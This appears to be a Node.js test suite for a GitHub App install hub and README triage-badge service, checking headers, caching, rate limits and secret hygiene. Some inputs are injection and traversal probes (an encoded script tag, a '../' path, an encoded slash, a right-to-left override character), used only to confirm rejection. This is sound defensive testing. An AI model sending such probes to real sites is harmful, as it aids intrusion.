  await withServer({githubWebhookOptions: {secret: SECRET, appId: APP_ID, privateKeyPem: PEM}, githubAppOptions: {appSlug: SLUG}}, async port => {
    for (const [host, origin] of [['gitbills.com', 'https://gitbills.com'], ['valun.tech', 'https://valun.tech']]) {
      const r = await req(port, 'GET', '/pilot/v1/gitbills/app-info', {host});
      assert.equal(r.status, 200);
      assert.match(r.headers['content-type'], /^application\/json/);
      assert.equal(r.headers['access-control-allow-origin'], '*');
      assert.equal(r.headers['cache-control'], 'public, max-age=60');
      assert.deepEqual(r.json, want(origin, LIVE));
      assert.equal(r.json.install_url, INSTALL_URL);
      assert.ok(!r.text.includes(SECRET) && !r.text.includes(APP_ID));
      const head = await req(port, 'HEAD', '/pilot/v1/gitbills/app-info', {host});
      assert.equal(head.status, 200);
      assert.equal(head.text, '');
      assert.equal(Number(head.headers['content-length']), Buffer.byteLength(r.text));
      const withAuth = await req(port, 'GET', '/pilot/v1/gitbills/app-info', {host, headers: {Authorization: 'Bearer made-up'}});
      assert.equal(withAuth.status, 200);
      assert.equal(withAuth.headers['access-control-allow-origin'], '*', 'a public read even with a bearer header');
    }
  });
  await withServer({githubWebhookOptions: {secret: undefined, appId: undefined, privateKeyPem: undefined}, githubAppOptions: {appSlug: SLUG}}, async port => {
    const r = await req(port, 'GET', '/pilot/v1/gitbills/app-info');
    assert.deepEqual([r.json.configured, r.json.app_slug, r.json.install_url], [false, SLUG, null]);
  });
  await withServer(null, async port => {
    const r = await req(port, 'GET', '/pilot/v1/gitbills/app-info', {host: 'gitbills.com'});
    assert.equal(r.status, 200);
    assert.deepEqual(r.json, want('https://gitbills.com', githubAppOptionsFromEnv()));
    assert.equal(r.headers['access-control-allow-origin'], '*');
  });
});

test('served: GET /app and /gitbills/app wear each host\'s nav under /study\'s CSP; a bad link is a 400 page; HEAD answers', async () => {
  for (const cfg of [{githubWebhookOptions: {secret: SECRET, appId: APP_ID, privateKeyPem: PEM}, githubAppOptions: {appSlug: SLUG}}, null]) {
    await withServer(cfg, async port => {
      for (const page of ['/app', '/gitbills/app']) {
        const gb = await req(port, 'GET', `${page}?repo=acme/widgets&utm_source=hn`, {host: 'gitbills.com'});
        assert.equal(gb.status, 200, page);
        assert.equal(gb.headers['content-security-policy'], APP_CSP);
        assert.match(gb.headers['content-type'], /^text\/html/);
        assert.ok(gb.text.includes(gitBillsNav('/app')));
        assert.doesNotMatch(gb.text, FORBIDDEN_RE);
        assert.ok(gb.text.includes('src="/badge/triage/acme/widgets.svg"'));
        assert.equal(gb.text.includes(INSTALL_URL), Boolean(cfg), 'the install link only where the App is configured');
        const vt = await req(port, 'GET', page, {host: 'valun.tech'});
        assert.equal(vt.status, 200);
        assert.ok(vt.text.includes(productNav('/app')));
        const json = await req(port, 'GET', `${page}?format=json`, {host: 'gitbills.com'});
        assert.equal(json.json.protocol, APP_PAGE_PROTOCOL);
        assert.equal(json.headers['access-control-allow-origin'], '*');
        const bad = await req(port, 'GET', `${page}?zqmarker=%3Cscript%3E`, {host: 'gitbills.com'});
        assert.equal(bad.status, 400);
        assert.equal(bad.headers['content-security-policy'], APP_CSP);
        assert.ok(bad.text.includes('This install hub link is not valid') && !bad.text.includes('zqmarker'));
        const head = await req(port, 'HEAD', page, {host: 'gitbills.com'});
        assert.equal(head.status, 200);
        assert.equal(head.text, '');
      }
    });
  }
});

test('served: /triage shows the App callout only when the App has an install link', async () => {
  await withServer({githubWebhookOptions: {secret: SECRET, appId: APP_ID, privateKeyPem: PEM}, githubAppOptions: {appSlug: SLUG}}, async port => {
    const page = await req(port, 'GET', '/triage', {host: 'gitbills.com'});
    assert.ok(page.text.includes(`<a href="${INSTALL_URL}">Install GitHub App</a>`));
    const json = await req(port, 'GET', '/triage?format=json', {host: 'gitbills.com'});
    assert.deepEqual(json.json.github_app, {install_url: INSTALL_URL, hub_path: '/app', hub_url: 'https://gitbills.com/app'});
  });
  await withServer({githubWebhookOptions: {secret: SECRET, appId: APP_ID, privateKeyPem: PEM}, githubAppOptions: {appSlug: undefined}}, async port => {
    const page = await req(port, 'GET', '/triage', {host: 'gitbills.com'});
    assert.ok(!page.text.includes('triage-app') && !page.text.includes('github.com/apps/'));
    assert.equal((await req(port, 'GET', '/triage?format=json', {host: 'gitbills.com'})).json.github_app, null);
  });
});

test('served: GET /badge/triage/{owner}/{repo}.svg: the shield\'s headers, one GitHub read per repository, the gate-url budget on misses only', async () => {
  const gh = fakeGithub({'acme/widgets': WIDGETS, 'acme/empty': {prs: []}, 'acme/third': {prs: []}});
  let now = Date.parse('2026-12-05T12:00:00Z');
  await withServer({fetchImpl: gh.fetchImpl, pilotGateUrlLimitPerMinute: 2}, async port => {
    const r = await req(port, 'GET', '/badge/triage/acme/widgets.svg', {host: 'gitbills.com'});
    assert.equal(r.status, 200);
    for (const [k, v] of Object.entries(TRIAGE_BADGE_HEADERS)) assert.equal(r.headers[k.toLowerCase()], v, k);
    assertShield(r.text, {left: 'gitbills triage', right: `1 needs attention ${MIDDOT} 1 ready ${MIDDOT} 3 need vouch`, fill: TRIAGE_BADGE_COLORS.attention});
    const reads = gh.calls.length;
    assert.ok(reads >= 2 && gh.calls.every(c => c.url.startsWith(`${API}/repos/acme/widgets`)));
    // Cached for every address and both hosts; HEAD answers as GET.
    const vt = await req(port, 'GET', '/badge/triage/Acme/Widgets.svg', {host: 'valun.tech'});
    assert.equal(vt.status, 200);
    assertShield(vt.text, {left: 'valun triage', right: `1 needs attention ${MIDDOT} 1 ready ${MIDDOT} 3 need vouch`, fill: TRIAGE_BADGE_COLORS.attention});
    const head = await req(port, 'HEAD', '/badge/triage/acme/widgets.svg');
    assert.deepEqual([head.status, head.text], [200, '']);
    assert.equal(gh.calls.length, reads, 'no new read');
    // The gate-url budget (2 a minute here) is spent on misses only: the second miss passes, the third is refused...
    assert.equal((await req(port, 'GET', '/badge/triage/acme/empty.svg')).status, 200);
    const over = await req(port, 'GET', '/badge/triage/acme/third.svg');
    assert.equal(over.status, 429);
    assert.equal(over.headers['cache-control'], 'no-store');
    assert.ok(Number(over.headers['retry-after']) >= 1);
    assertShield(over.text, {left: 'gitbills triage', right: 'unavailable', fill: TRIAGE_BADGE_COLORS.neutral});
    assert.ok(!gh.calls.some(c => c.url.includes('/acme/third/')), 'never read');
    // ...while cached shields keep answering.
    assert.equal((await req(port, 'GET', '/badge/triage/acme/widgets.svg')).status, 200);
    assert.equal((await req(port, 'GET', '/badge/triage/acme/empty.svg')).status, 200);
    // Invalid names: a 400 shield, no read (an encoded slash never makes a third segment).
    for (const bad of ['/badge/triage/a%2Fb/c.svg', '/badge/triage/a%20/b.svg', '/badge/triage/%E0%A4%A/x.svg', `/badge/triage/a/${'b'.repeat(101)}.svg`,
      '/badge/triage/a/%E2%80%AEb.svg']) {
      const r400 = await req(port, 'GET', bad);
      assert.equal(r400.status, 400, bad);
      assert.match(r400.headers['content-type'], /^image\/svg\+xml/);
      assertShield(r400.text, {left: 'gitbills triage', right: 'invalid repo', fill: TRIAGE_BADGE_COLORS.neutral});
    }
    assert.ok(gh.calls.every(c => /\/repos\/acme\/(?:widgets|empty)[/?]/.test(c.url)));
  }, {clock: () => now});
  // Missing and private repositories, served: the same 404 shield.
  const gh2 = fakeGithub({'acme/hidden': {prs: [prOf('acme/hidden', 1, 'insider', 'MEMBER', {isPrivate: true})]}});
  await withServer({fetchImpl: gh2.fetchImpl, githubToken: 'server-credential'}, async port => {
    const hidden = await req(port, 'GET', '/badge/triage/acme/hidden.svg');
    const missing = await req(port, 'GET', '/badge/triage/acme/missing.svg');
    assert.deepEqual([hidden.status, hidden.text, hidden.headers['cache-control']], [missing.status, missing.text, missing.headers['cache-control']]);
    assert.equal(hidden.status, 404);
    assert.equal(gh2.calls.filter(c => c.opts.headers?.Authorization === 'Bearer server-credential').length, gh2.calls.length, 'the credential, to api.github.com only');
  });
  // Without the network: 503 unavailable, never a read.
  await withServer(null, async port => {
    const r = await req(port, 'GET', '/badge/triage/acme/widgets.svg', {host: 'gitbills.com'});
    assert.equal(r.status, 503);
    assertShield(r.text, {left: 'gitbills triage', right: 'unavailable', fill: TRIAGE_BADGE_COLORS.neutral});
    assert.equal((await req(port, 'GET', '/badge/triage/../x.svg')).status, 404, 'a dot segment is resolved away before routing');
  });
  now += TRIAGE_BADGE_CACHE_MS;
});

test('served: the shared cache expires with the server\'s clock, and a GitHub rate limit holds every address back for a minute', async () => {
  let now = Date.parse('2026-12-05T12:00:00Z');
  const repos = {'acme/widgets': WIDGETS, 'acme/limited': {status: 403, headers: {'x-ratelimit-remaining': '0'}}};
  const gh = fakeGithub(repos);
  await withServer({fetchImpl: gh.fetchImpl}, async port => {
    assert.equal((await req(port, 'GET', '/badge/triage/acme/widgets.svg')).status, 200);
    const reads = gh.calls.length;
    now += TRIAGE_BADGE_CACHE_MS - 1000;
    assert.equal((await req(port, 'GET', '/badge/triage/acme/widgets.svg')).status, 200);
    assert.equal(gh.calls.length, reads);
    now += 1000;
    assert.equal((await req(port, 'GET', '/badge/triage/acme/widgets.svg')).status, 200);
    assert.ok(gh.calls.length > reads, 'read again after 10 minutes');

    const limited = await req(port, 'GET', '/badge/triage/acme/limited.svg');
    assert.equal(limited.status, 429);
    assert.equal(limited.headers['retry-after'], '60');
    const limitedReads = gh.calls.filter(c => c.url.includes('/acme/limited/')).length;
    now += 30_000;
    const again = await req(port, 'GET', '/badge/triage/acme/limited.svg', {host: 'valun.tech'});
    assert.equal(again.status, 429);
    assert.equal(again.headers['retry-after'], '30');
    assert.equal(gh.calls.filter(c => c.url.includes('/acme/limited/')).length, limitedReads, 'held back');
  }, {clock: () => now});
});

// ======================================================================================================================
// Hygiene
// ======================================================================================================================
test('the module scans clean under the three engines it serves, and holds no private word or hidden character', () => {
  const lines = MODULE_SOURCE.split('\n');
  if (lines.at(-1) === '') lines.pop();
  const file = 'lib/pilot/gitbills-app-install.mjs';
  const diff = [`diff --git a/${file} b/${file}`, 'new file mode 100644', '--- /dev/null', `+++ b/${file}`,
    `@@ -0,0 +1,${lines.length} @@`, ...lines.map(l => `+${l}`)].join('\n') + '\n';
  const deep = runDeepStaticSignals(diff);
  assert.equal(deep.signal_count, 0, JSON.stringify(deep.signals.map(s => [s.rule, lines[s.diff_line - 6]?.slice(0, 120)])));
  const audit = auditPrDiff(diff);
  assert.deepEqual([audit.secret_findings, audit.hunk_problems], [[], []]);
  const slop = evaluatePrSlopGate({diff, title: 'feat(app): GitHub App install hub and README triage shield'});
  assert.equal(slop.slop_detected, false, slop.reason_codes.join(', '));
  assert.equal(privateHit(MODULE_SOURCE), null);
  assert.deepEqual(hiddenIn(MODULE_SOURCE), []);
  assert.match(MODULE_SOURCE, /^[\x09\x0a\x20-\x7e]*$/, 'plain ASCII');
});

test('this file holds no private word and no raw special character', () => {
  const own = fs.readFileSync(new URL(import.meta.url), 'utf8');
  assert.equal(privateHit(own), null);
  assert.match(own, /^[\x09\x0a\x20-\x7e]*$/, 'plain ASCII');
});
